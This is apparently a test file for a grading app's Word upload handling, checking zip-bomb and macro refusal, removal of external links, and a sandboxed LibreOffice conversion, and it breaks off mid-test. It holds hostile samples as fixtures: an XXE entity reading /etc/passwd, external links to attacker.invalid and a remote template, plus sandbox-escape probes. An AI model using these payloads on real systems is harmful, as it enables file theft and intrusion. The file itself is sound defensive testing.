"""Word (.docx) uploads (owner 2026-12-17, plan docs/evidence/word-uploads/PLAN.md).

A .docx is decided by its bytes, checked (zip bomb, encryption, macros,
external links) and converted to a PDF by LibreOffice inside a Landlock
sandbox, one file per process, a few at a time per container. These tests
cover the module on its own; the routes are in assignments/tests_word_uploads.py.
"""

import io
import logging
import os
import shutil
import signal
import socket
import subprocess
import sys
import tempfile
import textwrap
import time
import weakref
import zipfile
from pathlib import Path
from unittest import skipIf, skipUnless
from unittest.mock import patch

import fitz
from django.conf import settings
from django.test import SimpleTestCase, override_settings

from audit.enums import ReasonCode
from AutoGrader import word_files, word_sandbox
from AutoGrader.reason_codes import ACCEPTED_FILE_TYPES, CodedError

REPO = Path(__file__).resolve().parent.parent
W_NS = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
R_NS = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
PKG_RELS = "http://schemas.openxmlformats.org/package/2006/relationships"
WORD_MAIN = (
    "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"
)
MACRO_MAIN = "application/vnd.ms-word.document.macroEnabled.main+xml"
TEMPLATE_MAIN = (
    "application/vnd.openxmlformats-officedocument.wordprocessingml.template.main+xml"
)
DOCX_MIME = "application/vnd.openxmlformats-officedocument.wordprocessingml.document"
OLE_MAGIC = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"
TEXT_BODY = '<w:p><w:r><w:t xml:space="preserve">Question 1: 42</w:t></w:r></w:p>'


def _entry(name):
    """A zip entry with a fixed date, so the same arguments give the same
    bytes (a test can compare a file it built twice)."""
    entry = zipfile.ZipInfo(name, date_time=(2026, 1, 1, 0, 0, 0))
    entry.compress_type = zipfile.ZIP_DEFLATED
    return entry


def docx_bytes(
    *,
    body=TEXT_BODY,
    pages=None,
    main_type=WORD_MAIN,
    document_rels="",
    settings_rels=None,
    extra=None,
):
    """A small, valid .docx built by hand (no Word needed). `pages` writes
    docProps/app.xml's <Pages>; `document_rels` adds Relationship elements to
    word/_rels/document.xml.rels; `extra` adds {name: bytes} entries."""
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr(
            _entry("[Content_Types].xml"),
            '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-'
            'package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            f'<Override PartName="/word/document.xml" ContentType={main_type!r}/>'
            "</Types>",
        )
        archive.writestr(
            _entry("_rels/.rels"),
            f'<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns={PKG_RELS!r}>'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/'
            'officeDocument/2006/relationships/officeDocument" '
            'Target="word/document.xml"/></Relationships>',
        )
        archive.writestr(
            _entry("word/document.xml"),
            f'<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w={W_NS!r} '
            f"xmlns:r={R_NS!r}><w:body>{body}</w:body></w:document>",
        )
        archive.writestr(
            _entry("word/_rels/document.xml.rels"),
            f'<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns={PKG_RELS!r}>'
            f"{document_rels}</Relationships>",
        )
        if settings_rels is not None:
            archive.writestr(
                _entry("word/_rels/settings.xml.rels"),
                f'<?xml version="1.0" encoding="UTF-8"?>'
                f"<Relationships xmlns={PKG_RELS!r}>{settings_rels}</Relationships>",
            )
        if pages is not None:
            archive.writestr(
                _entry("docProps/app.xml"),
                '<?xml version="1.0" encoding="UTF-8"?><Properties xmlns="http://'
                "schemas.openxmlformats.org/officeDocument/2006/extended-properties"
                f'"><Pages>{pages}</Pages></Properties>',
            )
        for name, data in (extra or {}).items():
            archive.writestr(_entry(name), data)
    return buffer.getvalue()


def pdf_bytes(pages=1):
    doc = fitz.open()
    for _ in range(pages):
        doc.new_page()
    data = doc.tobytes()
    doc.close()
    return data


EXTERNAL_RELS = (
    '<Relationship Id="rIdImg" Type="http://schemas.openxmlformats.org/'
    'officeDocument/2006/relationships/image" '
    'Target="http://attacker.invalid/pixel.png" TargetMode="External"/>'
    '<Relationship Id="rIdChunk" Type="http://schemas.openxmlformats.org/'
    'officeDocument/2006/relationships/aFChunk" '
    'Target="file:///etc/passwd" TargetMode="External"/>'
    '<Relationship Id="rIdLink" Type="http://schemas.openxmlformats.org/'
    'officeDocument/2006/relationships/hyperlink" '
    'Target="https://example.invalid/" TargetMode="External"/>'
    '<Relationship Id="rIdStyles" Type="http://schemas.openxmlformats.org/'
    'officeDocument/2006/relationships/styles" Target="styles.xml"/>'
)
TEMPLATE_REL = (
    '<Relationship Id="rIdTpl" Type="http://schemas.openxmlformats.org/'
    'officeDocument/2006/relationships/attachedTemplate" '
    'Target="\\\\attacker.invalid\\share\\evil.dotm" TargetMode="External"/>'
)


class WhatCountsAsAWordFile(SimpleTestCase):
    """Decided by the bytes. A file that says it is Word (.docx name or the
    docx type) but isn't a clean one is unreadable; anything else that isn't
    Word is left to today's refusal (None)."""

    def classify(self, name, data, content_type=DOCX_MIME):
        return word_files.classify(name, content_type, data)

    def assertUnreadable(self, name, data, content_type=DOCX_MIME):
        with self.assertRaises(word_files.WordUnreadable):
            self.classify(name, data, content_type)

    def test_a_real_docx_is_word(self):
        self.assertTrue(self.classify("answers.docx", docx_bytes()))

    def test_a_real_docx_sent_as_octet_stream_without_an_extension_is_word(self):
        self.assertTrue(
            self.classify("answers", docx_bytes(), "application/octet-stream")
        )

    def test_files_that_do_not_claim_word_are_left_to_todays_refusal(self):
        for name, data, content_type in (
            ("notes.txt", b"my answers", "text/plain"),
            ("answers", b"PK\x03\x04", "application/zip"),
            ("old.doc", OLE_MAGIC + b"\x00" * 600, "application/msword"),
            ("macro.docm", docx_bytes(main_type=MACRO_MAIN), "application/zip"),
            ("form.dotx", docx_bytes(main_type=TEMPLATE_MAIN), "application/zip"),
            ("sheet.zip", self.zip_without_a_body(), "application/zip"),
        ):
            with self.subTest(name=name):
                self.assertIsNone(self.classify(name, data, content_type))

    def test_a_file_named_docx_that_is_not_a_clean_word_file_is_unreadable(self):
        for name, data in (
            ("junk.docx", b"not a zip"),
            ("scan.docx", pdf_bytes()),
            ("locked.docx", OLE_MAGIC + b"\x00" * 600),  # password-protected
            ("truncated.docx", docx_bytes()[:200]),
            ("sheet.docx", self.zip_without_a_body()),
            ("macro.docx", docx_bytes(main_type=MACRO_MAIN)),
            ("form.docx", docx_bytes(main_type=TEMPLATE_MAIN)),
            ("vba.docx", docx_bytes(extra={"word/vbaProject.bin": b"\x00" * 64})),
        ):
            with self.subTest(name=name):
                self.assertUnreadable(name, data)

    def test_the_docx_type_without_a_docx_name_also_claims_word(self):
        self.assertUnreadable("answers", b"not a zip", DOCX_MIME)

    def test_a_zip_bomb_is_unreadable_before_anything_is_unpacked(self):
        many = {f"word/media/f{i}.xml": b"x" for i in range(50)}
        big = {"word/media/big.bin": os.urandom(5000)}
        for label, extra in (("entries", many), ("size", big)):
            with self.subTest(label), patch.object(
                word_files, "MAX_ZIP_ENTRIES", 40
            ), patch.object(word_files, "MAX_UNZIPPED_BYTES", 4000), patch(
                "zipfile.ZipFile.read",
                side_effect=AssertionError("no entry may be unpacked for a bomb"),
            ):
                self.assertUnreadable("bomb.docx", docx_bytes(extra=extra))

    def test_real_word_xml_is_not_mistaken_for_a_bomb(self):
        # Word's XML squeezes well; a long, repetitive table must still pass.
        rows = "<w:p><w:r><w:t>row</w:t></w:r></w:p>" * 60000
        self.assertTrue(self.classify("long.docx", docx_bytes(body=rows)))

    @staticmethod
    def zip_without_a_body():
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as archive:
            archive.writestr("xl/workbook.xml", "<workbook/>")
        return buffer.getvalue()


class WhatIsInTheDocument(SimpleTestCase):
    def test_text_or_a_picture_is_content_and_a_blank_document_is_not(self):
        self.assertTrue(word_files.has_content(docx_bytes()))
        self.assertTrue(
            word_files.has_content(
                docx_bytes(body="<w:p><w:r><w:drawing/></w:r></w:p>")
            )
        )
        self.assertFalse(word_files.has_content(docx_bytes(body="<w:p/>")))
        self.assertFalse(
            word_files.has_content(
                docx_bytes(
                    body='<w:p><w:r><w:t xml:space="preserve">   </w:t></w:r></w:p>'
                )
            )
        )


class TheDoorsPageFigure(SimpleTestCase):
    """Owner 5A: Word's saved <Pages> is the door's advisory figure."""

    def test_the_saved_page_count_is_read(self):
        self.assertEqual(word_files.page_figure(docx_bytes(pages=12)), 12)

    def test_a_missing_or_nonsense_count_is_none(self):
        for pages in (None, "abc", "0", "-3", "301"):
            with self.subTest(pages=pages):
                self.assertIsNone(word_files.page_figure(docx_bytes(pages=pages)))

    def test_a_hostile_app_xml_is_none(self):
        entity = (
            '<?xml version="1.0"?><!DOCTYPE p [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
            "<Properties><Pages>&x;</Pages></Properties>"
        )
        self.assertIsNone(
            word_files.page_figure(docx_bytes(extra={"docProps/app.xml": entity}))
        )


class ExternalLinksAreCutBeforeLibreOfficeReadsTheFile(SimpleTestCase):
    def test_no_external_target_is_left_and_internal_parts_are_untouched(self):
        original = docx_bytes(document_rels=EXTERNAL_RELS, settings_rels=TEMPLATE_REL)

        cleaned = word_files.without_external_links(original)

        with zipfile.ZipFile(io.BytesIO(cleaned)) as archive:
            rels = archive.read("word/_rels/document.xml.rels").decode()
            settings_rels = archive.read("word/_rels/settings.xml.rels").decode()
            body = archive.read("word/document.xml")
        for text in (rels, settings_rels):
            for target in ("attacker.invalid", "/etc/passwd", "example.invalid"):
                self.assertNotIn(target, text)
        self.assertIn('Target="styles.xml"', rels)
        self.assertIn('Id="rIdImg"', rels)  # the ids stay, so the body still parses
        with zipfile.ZipFile(io.BytesIO(original)) as archive:
            self.assertEqual(body, archive.read("word/document.xml"))

    def test_a_file_without_external_links_comes_back_as_it_was(self):
        original = docx_bytes()
        self.assertEqual(word_files.without_external_links(original), original)


def damaged(data, name, kind):
    """`data` with the entry `name` damaged: "deflate" (corrupt compressed
    bytes), "encrypted" (the flag is set) or "method" (an unknown one)."""
    broken = bytearray(data)
    with zipfile.ZipFile(io.BytesIO(data)) as archive:
        info, at = archive.getinfo(name), archive.start_dir
    start = info.header_offset + 30 + len(name)
    if kind == "deflate":
        size = min(40, info.compress_size)
        broken[start : start + size] = b"\xff" * size
    while broken[at : at + 4] == b"PK\x01\x02":
        lengths = [
            int.from_bytes(broken[at + i : at + i + 2], "little") for i in (28, 30, 32)
        ]
        if broken[at + 46 : at + 46 + lengths[0]] == name.encode():
            if kind == "encrypted":
                broken[at + 8] |= 1
                broken[info.header_offset + 6] |= 1
            if kind == "method":
                broken[at + 10] = broken[info.header_offset + 8] = 99
        at += 46 + sum(lengths)
    return bytes(broken)


class ADamagedZipIsACodedRefusal(SimpleTestCase):
    """Reading a zip entry can raise zlib.error, RuntimeError (encrypted) or
    NotImplementedError (unknown method), not only BadZipFile."""

    KINDS = ("deflate", "encrypted", "method")

    def test_classify(self):
        for kind in self.KINDS:
            data = damaged(docx_bytes(), "[Content_Types].xml", kind)
            with self.subTest(kind):
                with self.assertRaises(word_files.WordUnreadable):
                    word_files.classify("a.docx", DOCX_MIME, data)
                self.assertIsNone(
                    word_files.classify("a", "application/octet-stream", data)
                )

    def test_has_content(self):
        for kind in self.KINDS:
            data = damaged(docx_bytes(), "word/document.xml", kind)
            with self.subTest(kind), self.assertRaises(word_files.WordUnreadable):
                word_files.has_content(data)

    def test_page_figure(self):
        for kind in self.KINDS:
            data = damaged(docx_bytes(pages=4), "docProps/app.xml", kind)
            with self.subTest(kind):
                self.assertIsNone(word_files.page_figure(data))

    def test_without_external_links(self):
        for kind in self.KINDS:
            data = damaged(docx_bytes(), "word/_rels/document.xml.rels", kind)
            with self.subTest(kind), self.assertRaises(word_files.WordUnreadable):
                word_files.without_external_links(data)


class TheSandboxCheck(SimpleTestCase):
    """Ready only when the converter can't reach the network; the check never
    raises, and a check that could not run is tried again later."""

    def setUp(self):
        state = patch.dict(word_files._sandbox, clear=True)
        state.start()
        self.addCleanup(state.stop)

    def ready(self, **probe):
        with patch.object(word_files.subprocess, "run", **probe) as run:
            return word_files.sandbox_ready(), run

    def test_the_probe_decides_and_is_run_once(self):
        for answer, expected in (("yes", True), ("no", False)):
            word_files._sandbox.clear()
            done = subprocess.CompletedProcess(
                [], 0, f"abi=3 netns=no ready={answer}\n"
            )
            with self.subTest(answer):
                self.assertIs(self.ready(return_value=done)[0], expected)
                again, run = self.ready(side_effect=AssertionError("cached"))
                self.assertIs(again, expected)
                run.assert_not_called()

    def test_a_probe_that_cannot_run_is_not_ready_and_is_tried_again(self):
        good = subprocess.CompletedProcess([], 0, "abi=8 netns=yes ready=yes\n")
        for error in (subprocess.TimeoutExpired("probe", 1), OSError("no fork")):
            word_files._sandbox.clear()
            with self.subTest(type(error).__name__):
                self.assertFalse(self.ready(side_effect=error)[0])
                self.assertFalse(self.ready(return_value=good)[0])  # not every call
                word_files._sandbox["until"] = 0
                self.assertTrue(self.ready(return_value=good)[0])

    def test_the_network_rule(self):
        for netns, abi, expected in (
            (False, 0, False),
            (True, 0, False),
            (False, 1, False),
            (False, 3, False),
            (True, 1, True),
            (False, 4, True),
        ):
            with self.subTest(netns=netns, abi=abi):
                self.assertIs(word_sandbox.contained(netns, abi), expected)

    def test_the_wrapper_enforces_the_rule_itself(self):
        argv = ["--work", "/tmp/x", "--", "/bin/true"]
        with patch.object(
            word_sandbox, "private_network", return_value=False
        ), patch.object(word_sandbox, "abi_version", return_value=3), patch.object(
            word_sandbox, "lock_down"
        ) as lock_down, patch.object(
            word_sandbox.os, "execv"
        ) as execv:
            self.assertEqual(word_sandbox.main(argv), word_files.SANDBOX_FAILED)
        lock_down.assert_not_called()
        execv.assert_not_called()


class TheAcceptedTypesFollowTheSwitch(SimpleTestCase):
    def setUp(self):
        ready = patch.object(word_files, "sandbox_ready", return_value=True)
        self.ready = ready.start()
        self.addCleanup(ready.stop)

    def test_without_the_sandbox_the_message_lists_todays_types(self):
        self.ready.return_value = False
        self.assertNotIn("Word", self.render())

    def test_the_approved_list_names_word(self):
        self.assertEqual(ACCEPTED_FILE_TYPES, "PDF, Word (.docx), JPEG, PNG, GIF, WebP")

    def render(self):
        return str(
            CodedError(
                ReasonCode.FILE_TYPE_UNSUPPORTED,
                params={"file_name": "notes.txt", "detected_type": "TXT"},
            )
        )

    def test_switched_on_the_message_lists_word(self):
        self.assertIn("PDF, Word (.docx), JPEG, PNG, GIF, WebP", self.render())

    @override_settings(WORD_UPLOADS_ENABLED=False)
    def test_switched_off_the_message_lists_todays_types(self):
        message = self.render()
        self.assertIn("Accepted types: PDF, JPEG, PNG, GIF, WebP.", message)
        self.assertNotIn("Word", message)


class SlotsPerContainer(SimpleTestCase):
    """Owner (2026-12-17): web 1, worker 2. flock slot files, so a holder
    that dies frees its slot."""

    def setUp(self):
        self.slot_dir = tempfile.mkdtemp(prefix="word-slots-test-")
        self.addCleanup(shutil.rmtree, self.slot_dir, True)
        target = patch.object(word_files, "slot_root", return_value=Path(self.slot_dir))
        target.start()
        self.addCleanup(target.stop)

    def hold_in_another_process(self, role, index=0):
        path = Path(self.slot_dir) / role / f"slot-{index}"
        path.parent.mkdir(parents=True, exist_ok=True)
        holder = subprocess.Popen(
            [
                sys.executable,
                "-c",
                textwrap.dedent(
                    f"""
                    import fcntl, os, sys, time
                    fd = os.open({str(path)!r}, os.O_CREAT | os.O_RDWR, 0o600)
                    fcntl.flock(fd, fcntl.LOCK_EX)
                    sys.stdout.write("held\\n"); sys.stdout.flush()
                    time.sleep(60)
                    """
                ),
            ],
            stdout=subprocess.PIPE,
        )
        self.addCleanup(holder.kill)
        assert holder.stdout is not None
        self.assertEqual(holder.stdout.readline(), b"held\n")
        return holder

    def test_the_web_has_one_slot_and_waits_then_gives_up(self):
        self.hold_in_another_process("web")
        started = time.monotonic()
        with self.assertRaises(word_files.WordConversionBusy):
            with word_files.conversion_slot(in_worker=False, wait_seconds=0.6):
                self.fail("the only web slot is taken")
        self.assertGreaterEqual(time.monotonic() - started, 0.5)

    def test_the_worker_has_two_slots(self):
        self.hold_in_another_process("worker", 0)
        with word_files.conversion_slot(in_worker=True, wait_seconds=0.3):
            pass  # the second slot is free

    def test_a_holder_that_dies_frees_its_slot(self):
        holder = self.hold_in_another_process("web")
        holder.send_signal(signal.SIGKILL)
        holder.wait()
        with word_files.conversion_slot(in_worker=False, wait_seconds=1):
            pass

    def test_the_worker_waits_longer_than_the_web(self):
        self.assertEqual(word_files.slot_wait_seconds(in_worker=False), 20)
        self.assertEqual(word_files.slot_wait_seconds(in_worker=True), 120)
        self.assertEqual(word_files.slot_count(in_worker=False), 1)
        self.assertEqual(word_files.slot_count(in_worker=True), 2)


class FakeSoffice:
    """Stands in for subprocess.Popen of the sandbox: records the command and
    environment, and writes the PDF LibreOffice would (or doesn't)."""

    def __init__(self, *, pdf=None, returncode=0, hang=False):
        self.pdf = pdf if pdf is not None else pdf_bytes(2)
        self.returncode = returncode
        self.hang = hang
        self.calls = []
        self.seen_docx = None

    def __call__(self, cmd, **kwargs):
        self.calls.append((cmd, kwargs))
        workdir = Path(kwargs["cwd"])
        self.seen_docx = (workdir / "in.docx").read_bytes()
        if self.pdf and not self.hang and self.returncode == 0:
            (workdir / "out").mkdir(exist_ok=True)
            (workdir / "out" / "in.pdf").write_bytes(self.pdf)
        fake = self

        class Process:
            pid = 4242

            def wait(self, timeout=None):
                if fake.hang:
                    raise subprocess.TimeoutExpired(cmd, timeout)
                return fake.returncode

        return Process()


@override_settings(WORD_UPLOADS_ENABLED=True)
class Converting(SimpleTestCase):
    def setUp(self):
        self.slot_dir = tempfile.mkdtemp(prefix="word-slots-test-")
        self.addCleanup(shutil.rmtree, self.slot_dir, True)
        for target in (
            patch.object(word_files, "slot_root", return_value=Path(self.slot_dir)),
            patch.object(word_files, "sandbox_ready", return_value=True),
        ):
            target.start()
            self.addCleanup(target.stop)

    def convert(self, fake, data=None):
        with patch("AutoGrader.word_files.subprocess.Popen", side_effect=fake):
            return word_files.convert_to_pdf(data or docx_bytes())

    def test_the_pdf_libreoffice_wrote_comes_back(self):
        written = pdf_bytes(3)
        fake = FakeSoffice(pdf=written)
        self.assertEqual(self.convert(fake), written)
        [(cmd, kwargs)] = fake.calls
        self.assertIn("--infilter=MS Word 2007 XML", cmd)
        self.assertIn(str(REPO / "AutoGrader" / "word_sandbox.py"), cmd)
        self.assertTrue(kwargs["start_new_session"])

    def test_soffice_gets_only_four_environment_names(self):
        fake = FakeSoffice()
        leak = {"WORD_TEST_SECRET": "should-not-leak"}  # pragma: allowlist secret
        with patch.dict(os.environ, leak):
            self.convert(fake)
        [(_, kwargs)] = fake.calls
        self.assertEqual(set(kwargs["env"]), {"PATH", "HOME", "TMPDIR", "LANG"})
        self.assertEqual(kwargs["env"]["HOME"], kwargs["cwd"])

    def test_libreoffice_reads_the_file_without_its_external_links(self):
        fake = FakeSoffice()
        self.convert(fake, docx_bytes(document_rels=EXTERNAL_RELS))
        assert fake.seen_docx is not None
        with zipfile.ZipFile(io.BytesIO(fake.seen_docx)) as archive:
            self.assertNotIn(
                b"attacker.invalid", archive.read("word/_rels/document.xml.rels")
            )

    def test_a_timeout_kills_the_whole_group_and_leaves_no_temp_dir(self):
        fake = FakeSoffice(hang=True)
        with patch("AutoGrader.word_files.os.killpg") as killpg, self.assertRaises(
            word_files.WordUnreadable
        ):
            self.convert(fake)
        killpg.assert_called_once_with(4242, signal.SIGKILL)
        [(_, kwargs)] = fake.calls
        self.assertFalse(Path(kwargs["cwd"]).exists())

    def test_a_failed_or_empty_or_wrong_output_is_unreadable(self):
        for fake in (
            FakeSoffice(returncode=1),
            FakeSoffice(pdf=b""),
            FakeSoffice(pdf=b"<html>not a pdf</html>"),
        ):
            with self.subTest(fake=fake), self.assertRaises(word_files.WordUnreadable):
                self.convert(fake)

    @override_settings(WORD_UPLOADS_ENABLED=False)
    def test_switched_off_nothing_runs(self):
        fake = FakeSoffice()
        with self.assertRaises(word_files.WordUploadsOff):
            self.convert(fake)
        self.assertEqual(fake.calls, [])

    def test_without_the_sandbox_word_is_refused_with_one_alert_and_no_file_name(self):
        fake = FakeSoffice()
        with patch.object(
            word_files, "sandbox_ready", return_value=False
        ), self.assertLogs(
            "AutoGrader.word_files", logging.ERROR
        ) as logs, self.assertRaises(
            word_files.WordUploadsOff
        ):
            self.convert(fake)
        self.assertEqual(fake.calls, [])
        self.assertTrue(any("sandbox unavailable" in line for line in logs.output))


LANDLOCK = word_files.landlock_abi() if sys.platform == "linux" else 0


def _probe_here():
    """What the wrapper decides on this host (Ubuntu's AppArmor may forbid the
    private network; then Landlock 4+ decides)."""
    if LANDLOCK < 1:
        return ""
    return subprocess.run(  # nosec B603 - fixed argv
        [sys.executable, "-I", str(word_files.SANDBOX_SCRIPT), "--probe"],
        capture_output=True,
        text=True,
        timeout=30,
        check=False,
    ).stdout


SANDBOX_READY = "ready=yes" in _probe_here().split()


class _InsideTheSandbox(SimpleTestCase):
    def setUp(self):
        self.work = Path(tempfile.mkdtemp(prefix="word-sandbox-test-"))
        self.addCleanup(shutil.rmtree, self.work, True)
        self.outside = Path(tempfile.mkdtemp(prefix="word-outside-test-"))
        self.addCleanup(shutil.rmtree, self.outside, True)
        (self.outside / "secret.txt").write_text("secret")

    def run_inside(self, script):
        command = word_files.sandbox_command(
            self.work,
            [sys.executable, "-I", "-c", script],
            extra_read_only=[sys.prefix, sys.base_prefix],
        )
        return subprocess.run(
            command,
            env={"PATH": "/usr/bin:/bin", "HOME": str(self.work), "LANG": "C.UTF-8"},
            capture_output=True,
            text=True,
            timeout=30,
            check=False,
        )


@skipUnless(SANDBOX_READY, "the sandbox can't be applied here (Word fails closed)")
class TheSandboxHolds(_InsideTheSandbox):
    """The wrapper itself, on this kernel: everything outside the allow-list
    is closed to the converted file's code."""

    def test_its_work_dir_is_writable(self):
        done = self.run_inside(
            f"open({str(self.work / 'out.txt')!r}, 'w').write('ok'); print('wrote')"
        )
        self.assertIn("wrote", done.stdout, done.stderr)

    def test_a_file_outside_cannot_be_read_or_written(self):
        done = self.run_inside(
            textwrap.dedent(
                f"""
                for action in ("read", "write"):
                    try:
                        if action == "read":
                            open({str(self.outside / 'secret.txt')!r}).read()
                        else:
                            open({str(self.outside / 'new.txt')!r}, "w").write("x")
                        print(action, "allowed")
                    except PermissionError:
                        print(action, "denied")
                """
            )
        )
        self.assertIn("read denied", done.stdout, done.stderr)
        self.assertIn("write denied", done.stdout, done.stderr)

    def test_another_process_environment_cannot_be_read(self):
        sibling = subprocess.Popen(
            [sys.executable, "-c", "import time; time.sleep(30)"],
            env={**os.environ, "WORD_SANDBOX_TEST_VALUE": "hidden"},
        )
        self.addCleanup(sibling.kill)
        done = self.run_inside(
            textwrap.dedent(
                f"""
                try:
                    open("/proc/{sibling.pid}/environ", "rb").read()
                    print("environ readable")
                except PermissionError:
                    print("environ denied")
                """
            )
        )
        self.assertIn("environ denied", done.stdout, done.stderr)

    @skipUnless(LANDLOCK >= 4, "TCP rules need Landlock ABI 4")
    def test_no_tcp_connection_can_be_made(self):
        listener = socket.socket()
        listener.bind(("127.0.0.1", 0))
        listener.listen(1)
        self.addCleanup(listener.close)
        port = listener.getsockname()[1]
        done = self.run_inside(
            textwrap.dedent(
                f"""
                import socket
                try:
                    socket.create_connection(("127.0.0.1", {port}), timeout=3)
                    print("connected")
                except OSError:
                    print("no connection")
                """
            )
        )
        self.assertIn("no connection", done.stdout, done.stderr)

    def test_only_unix_sockets_can_be_made(self):
        # UDP and DNS too, whether or not the platform gives a private network.
        done = self.run_inside(
            textwrap.dedent(
                """
                import socket
                for family in ("AF_INET", "AF_INET6", "AF_UNIX"):
                    for kind in ("SOCK_STREAM", "SOCK_DGRAM"):
                        try:
                            socket.socket(
                                getattr(socket, family), getattr(socket, kind)
                            ).close()
                            print(family, kind, "made")
                        except PermissionError:
                            print(family, kind, "refused")
                """
            )
        )
        self.assertEqual(
            done.stdout.split("\n")[:-1],
            [
                "AF_INET SOCK_STREAM refused",
                "AF_INET SOCK_DGRAM refused",
                "AF_INET6 SOCK_STREAM refused",
                "AF_INET6 SOCK_DGRAM refused",
                "AF_UNIX SOCK_STREAM made",
                "AF_UNIX SOCK_DGRAM made",
            ],
            done.stderr,
        )

    def test_a_command_that_cannot_start_is_a_sandbox_failure(self):
        # LibreOffice missing is ours, not a damaged file.
        done = subprocess.run(
            word_files.sandbox_command(self.work, ["/nonexistent/soffice"]),
            capture_output=True,
            timeout=30,
            check=False,
        )
        self.assertEqual(done.returncode, word_files.SANDBOX_FAILED)


@skipIf(SANDBOX_READY, "the sandbox can be applied here")
class TheSandboxFailsClosed(_InsideTheSandbox):
    def test_nothing_runs_and_it_is_a_sandbox_failure(self):
        done = self.run_inside("print('ran')")
        self.assertEqual(done.returncode, word_files.SANDBOX_FAILED, done.stderr)
        self.assertNotIn("ran", done.stdout)


#: Ubuntu's AppArmor userns rule, simulated whatever this host allows:
#: unshare() works (a no-op here), then the setgroups/uid_map/gid_map write is
#: refused - everywhere, or only after the trial child got through ("parent").
REFUSED_MAP = textwrap.dedent(
    """
    import builtins, io, os, sys
    sys.path.insert(0, sys.argv.pop(1))
    import word_sandbox
    PARENT, WHERE = os.getpid(), sys.argv.pop(1)
    MAPS = ("/proc/self/setgroups", "/proc/self/uid_map", "/proc/self/gid_map")
    real_open = builtins.open
    def refusing_open(path, *args, **kwargs):
        if str(path) not in MAPS:
            return real_open(path, *args, **kwargs)
        if WHERE == "everywhere" or os.getpid() == PARENT:
            raise PermissionError(13, "Permission denied", str(path))
        return io.StringIO()
    os.unshare = lambda flags: None
    builtins.open = refusing_open
    sys.exit(word_sandbox.main(sys.argv[1:]))
    """
)


@skipUnless(LANDLOCK >= 1, "needs Linux with Landlock")
class ARefusedNamespaceIsNeverHalfMade(_InsideTheSandbox):
    """GradeA-dev CI on ubuntu-26.04 (2026-12-18): the uid_map write was
    refused after unshare(); the wrapper crashed and every Word file failed."""

    def wrapper(self, where, *args):
        script = self.work / "refused_map.py"
        script.write_text(REFUSED_MAP)
        return subprocess.run(  # nosec B603 - fixed argv
            [
                sys.executable,
                "-I",
                str(script),
                str(word_files.SANDBOX_SCRIPT.parent),
                where,
                *args,
            ],
            capture_output=True,
            text=True,
            timeout=30,
            check=False,
        )

    def inside(self, where):
        command = word_files.sandbox_command(
            self.outside,
            [sys.executable, "-I", "-c", "print('inside')"],
            extra_read_only=[sys.prefix, sys.base_prefix],
        )
        return self.wrapper(where, *command[3:])

    def test_the_probe_answers_without_a_private_network(self):
        allowed = "yes" if word_sandbox.contained(False, LANDLOCK) else "no"
        done = self.wrapper("everywhere", "--probe")
        self.assertEqual(
            done.stdout.strip(), f"abi={LANDLOCK} netns=no ready={allowed}", done.stderr
        )

    def test_the_command_runs_under_landlock_and_seccomp_where_the_rule_allows(self):
        done = self.inside("everywhere")
        if word_sandbox.contained(False, LANDLOCK):
            self.assertEqual(done.stdout.strip(), "inside", done.stderr)
        else:
            self.assertEqual(done.returncode, word_files.SANDBOX_FAILED, done.stderr)

    def test_a_namespace_that_breaks_after_its_trial_is_never_used(self):
        done = self.wrapper("parent", "--probe")
        self.assertEqual(
            done.stdout.strip(), f"abi={LANDLOCK} netns=no ready=no", done.stderr
        )
        done = self.inside("parent")
        self.assertEqual(done.returncode, word_files.SANDBOX_FAILED, done.stderr)
        self.assertEqual(done.stdout, "")


SOFFICE = Path(getattr(settings, "WORD_SOFFICE_PATH", "") or "/nonexistent")


@skipUnless(SANDBOX_READY and SOFFICE.exists(), "needs LibreOffice and the sandbox")
@override_settings(WORD_UPLOADS_ENABLED=True)
class RealLibreOffice(SimpleTestCase):
    """The real converter in its sandbox (runs in the built image, and here
    when WORD_SOFFICE_PATH points at an unpacked LibreOffice)."""

    def setUp(self):
        self.slot_dir = tempfile.mkdtemp(prefix="word-slots-test-")
        self.addCleanup(shutil.rmtree, self.slot_dir, True)
        target = patch.object(word_files, "slot_root", return_value=Path(self.slot_dir))
        target.start()
        self.addCleanup(target.stop)

    def test_a_docx_becomes_a_pdf(self):
        pdf = word_files.convert_to_pdf(docx_bytes(document_rels=EXTERNAL_RELS))
        self.assertTrue(pdf.startswith(b"%PDF-"))
        with fitz.open(stream=pdf, filetype="pdf") as doc:
            self.assertGreaterEqual(doc.page_count, 1)
            self.assertIn("Question 1: 42", doc[0].get_text())

    def test_bytes_that_are_not_word_are_refused_by_the_forced_filter(self):
        # LibreOffice left to guess turns junk into a 1-page PDF (PLAN §9).
        with self.assertRaises(word_files.WordUnreadable):
            word_files.convert_to_pdf(b"not a zip at all")


@skipUnless(sys.platform == "linux", "prctl is Linux only")
class AppProcessesAreNotDumpable(SimpleTestCase):
    """§4.1 layer 4: set in-process, so it holds whatever start command
    Railway uses (the worker doesn't run scripts/start-worker.sh)."""

    def dumpable_after(self, code):
        done = subprocess.run(
            [
                sys.executable,
                "-c",
                code + "\nimport ctypes\n"
                "print('dumpable', ctypes.CDLL(None).prctl(3, 0, 0, 0, 0))",
            ],
            cwd=REPO,
            env={**os.environ, "DJANGO_SETTINGS_MODULE": "AutoGrader.settings"},
            capture_output=True,
            text=True,
            timeout=120,
            check=False,
        )
        return done.stdout.strip().splitlines()[-1:] or [done.stderr[-400:]]

    def test_the_helper_makes_the_process_not_dumpable(self):
        self.assertEqual(
            self.dumpable_after(
                "from AutoGrader.process_hardening import make_non_dumpable\n"
                "make_non_dumpable()"
            ),
            ["dumpable 0"],
        )

    def test_the_celery_app_import_sets_it(self):
        self.assertEqual(
